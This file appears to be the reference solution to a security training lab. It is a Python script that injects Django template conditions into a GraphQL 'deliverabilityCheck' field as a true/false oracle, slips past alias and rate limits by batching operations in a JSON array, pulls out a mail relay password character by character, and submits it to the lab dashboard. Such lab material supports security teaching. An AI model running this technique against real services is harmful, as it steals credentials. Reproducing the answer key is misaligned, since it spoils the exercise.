#!/usr/bin/env python3
"""GQL-VH-02 Deliverability: aliases capped, batches not. Reference solution.

    python3 solution.py --app http://127.0.0.1:8580 --academy http://127.0.0.1:8590

The notifications API (/graphql/notifications) answers deliverabilityCheck with true or false only: true when the
message renders with text, false when it renders empty or cannot be rendered. The notification service renders it
with Django templates and the mail relay object in the context. An operation may use 5 aliases and cost 50 (a
check costs 10), and requests with checks are limited to 10 a minute per key; but the endpoint also takes a JSON
array of up to 20 operations in one request, each checked on its own and counted once. The script extracts the
8-character relay password one position at a time, all 36 candidates of a position in one request (8 operations
of at most 5 aliased checks), and submits it on the lab page.
Python 3 standard library only. Exit status 0: the dashboard accepted the password; 1: a step was blocked (the
patched build stops at step 2).
"""
from __future__ import annotations

import argparse
import html
import http.cookiejar
import json
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

LAB_ID = "api-gql-vh-batched-oracle"
ENDPOINT = "/graphql/notifications"
ALPHABET = "0123456789abcdefghijklmnopqrstuvwxyz"
ALIASES = 5                                  # per operation
FIELD_QUERY = '{ __type(name: "Query") { fields { name args { name } } } }'


class Blocked(Exception):
    """A step did not work: the patched build stops the chain here."""


class Response:
    def __init__(self, status: int, headers, text: str):
        self.status, self.headers, self.text = status, headers, text

    def json(self):
        try:
            return json.loads(self.text) if self.text else None
        except ValueError:
            return None


class Browser:
    """A cookie-keeping browser session for HTML forms with a CSRF token."""

    def __init__(self, base: str):
        self.base = base.rstrip("/")
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))

    def page(self, path: str) -> str:
        with self.opener.open(self.base + path, timeout=60) as resp:
            return resp.read().decode()

    def post_form(self, path: str, fields: dict, csrf_from: str | None = None) -> tuple[int, str]:
        token = re.search(r'name="csrf_token" value="([^"]+)"', self.page(csrf_from or path)).group(1)
        data = urllib.parse.urlencode({**fields, "csrf_token": html.unescape(token)}).encode()
        try:
            with self.opener.open(self.base + path, data, timeout=60) as resp:
                return resp.status, resp.read().decode()
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode()


class NexaFlow(Browser):
    """NexaFlow through the gateway: a signed-in browser session for pages, the account's API key for the API."""

    def __init__(self, app: str, user: str, password: str):
        super().__init__(app)
        self.post_form("/login", {"username": user, "password": password})
        match = re.search(r"nfk_[0-9a-f]{32}", self.page("/account"))
        if not match:
            raise Blocked(f"step 0: could not sign in to NexaFlow as {user}")
        self.key = match.group(0)

    def post(self, body) -> Response:
        req = urllib.request.Request(self.base + ENDPOINT, data=json.dumps(body).encode(), method="POST",
                                     headers={"X-API-Key": self.key, "Content-Type": "application/json"})
        try:
            with urllib.request.urlopen(req, timeout=120) as resp:
                return Response(resp.status, resp.headers, resp.read().decode())
        except urllib.error.HTTPError as err:
            return Response(err.code, err.headers, err.read().decode())

    def notifications(self, body) -> Response:
        """One request to the notifications API; waits out the rate limit if it is reached."""
        while True:
            r = self.post(body)
            if r.status != 429:
                return r
            wait = int(r.headers.get("Retry-After") or 5)
            print(f"    rate limit reached: waiting {wait} s")
            time.sleep(wait)


def literal(text: str) -> str:
    """A GraphQL string literal (JSON's escapes are GraphQL's)."""
    return json.dumps(text)


def operation(checks: dict[str, str]) -> str:
    """One operation of aliased checks: alias -> Django condition."""
    return "{ " + " ".join(f"{alias}: deliverabilityCheck(template: "
                           f"{literal('{% if ' + cond + ' %}x{% endif %}')})" for alias, cond in checks.items()) + " }"


def answers(r: Response, step: int) -> dict[str, bool]:
    doc = r.json()
    items = doc if isinstance(doc, list) else [doc or {}]
    out: dict[str, bool] = {}
    for item in items:
        if item.get("errors") or not isinstance(item.get("data"), dict):
            raise Blocked(f"step {step}: unexpected answer {r.status}: {json.dumps(item)[:300]}")
        out.update(item["data"])
    return out


def step1_endpoint(nf: NexaFlow) -> None:
    developers = nf.page("/developers")
    if ENDPOINT not in developers:
        raise Blocked("step 1: the Developers page does not list the notifications API")
    doc = nf.notifications({"query": FIELD_QUERY}).json() or {}
    fields = {f["name"]: [a["name"] for a in f["args"]] for f in doc["data"]["__type"]["fields"]}
    notices = nf.notifications({"query": "{ notificationTemplates { name workflow body } }"}).json()
    relay = [t for t in notices["data"]["notificationTemplates"] if "relay." in t["body"]]
    print(f"[1] {ENDPOINT}: {fields}")
    print(f"    {relay[0]['name']!r} ({relay[0]['workflow']}): {relay[0]['body'][:140]}…")


def step2_oracle(nf: NexaFlow) -> int:
    checks = {"known_true": "request.number", "known_false": "request.nosuch",
              "relay_object": "relay", "password": "relay.password", "length8": "relay.password|length == 8"}
    out = answers(nf.notifications({"query": operation(checks)}), 2)
    print(f"[2] one operation, five aliased checks: {out}")
    if not (out["known_true"] and not out["known_false"]):
        raise Blocked("step 2: the check does not follow the condition")
    if not out["password"]:
        raise Blocked("step 2: the relay in the message context has no password (relay.password is empty)")
    if not out["length8"]:
        raise Blocked("step 2: the relay password is not 8 characters long")
    return 8


def step3_limits(nf: NexaFlow) -> None:
    six = nf.notifications({"query": operation({f"a{i}": "request.number" for i in range(6)})})
    print(f"[3] six aliases: {six.status} {(six.json() or {}).get('errors', [{}])[0].get('message')}")
    pair = nf.notifications([{"query": operation({"a": "request.number"})},
                             {"query": operation({"b": "request.nosuch"})}])
    print(f"    a JSON array of two operations: {pair.status} {pair.text.strip()}")
    if pair.status != 200 or not isinstance(pair.json(), list):
        raise Blocked("step 3: the endpoint does not take batches")


def extract(nf: NexaFlow, length: int) -> tuple[str, int]:
    """One request per position: every candidate for the next character, 5 aliased checks an operation."""
    found, requests_sent = "", 0
    for position in range(length):
        candidates = {f"c{i}": c for i, c in enumerate(ALPHABET)}
        conditions = {alias: f'relay.password|slice:":{position + 1}" == "{found + c}"' for alias, c in candidates.items()}
        aliases = list(conditions)
        batch = [{"query": operation({a: conditions[a] for a in aliases[i:i + ALIASES]})}
                 for i in range(0, len(aliases), ALIASES)]
        out = answers(nf.notifications(batch), 3)
        requests_sent += 1
        hits = [candidates[a] for a, ok in out.items() if ok]
        if len(hits) != 1:
            raise Blocked(f"step 3: position {position + 1} matched {hits!r}")
        found += hits[0]
        print(f"    {found} ({len(batch)} operations, {len(aliases)} checks, one request)")
    return found, requests_sent


def submit(academy: str, secret: str) -> bool:
    """Submit the password on the lab page, the way the dashboard's form does, and read the lab's status."""
    dashboard = Browser(academy)
    try:
        dashboard.post_form(f"/labs/{LAB_ID}/submit", {"secret": secret}, csrf_from=f"/labs/{LAB_ID}")
        for _ in range(20):
            status = json.loads(dashboard.page(f"/api/labs/{LAB_ID}/status"))
            if status.get("solved"):
                return True
            time.sleep(0.5)
    except (urllib.error.URLError, ValueError, AttributeError) as exc:
        raise Blocked(f"step 4: the dashboard at {academy} did not take the answer ({exc})") from None
    return False


def solve(args) -> str:
    nf = NexaFlow(args.app, args.user, args.password)
    print(f"[0] signed in as {args.user}; API key {nf.key[:8]}…")
    started = time.time()
    step1_endpoint(nf)
    length = step2_oracle(nf)
    step3_limits(nf)
    secret, sent = extract(nf, length)
    print(f"[3] relay password {secret}: {sent} requests, {time.time() - started:.0f} s")
    if not submit(args.academy, secret):
        raise Blocked("step 4: the dashboard did not accept the password")
    print("[4] submitted on the lab page: accepted, lab solved")
    return secret


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--app", default="http://127.0.0.1:8580", help="NexaFlow base URL")
    parser.add_argument("--academy", default="http://127.0.0.1:8590", help="training dashboard base URL")
    parser.add_argument("--user", default="priya.raman")
    parser.add_argument("--password", default="NexaFlow!2026")
    args = parser.parse_args()
    try:
        secret = solve(args)
    except Blocked as exc:
        print(f"BLOCKED at {exc}")
        return 1
    print(f"OBJECTIVE: the mail relay password is {secret}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
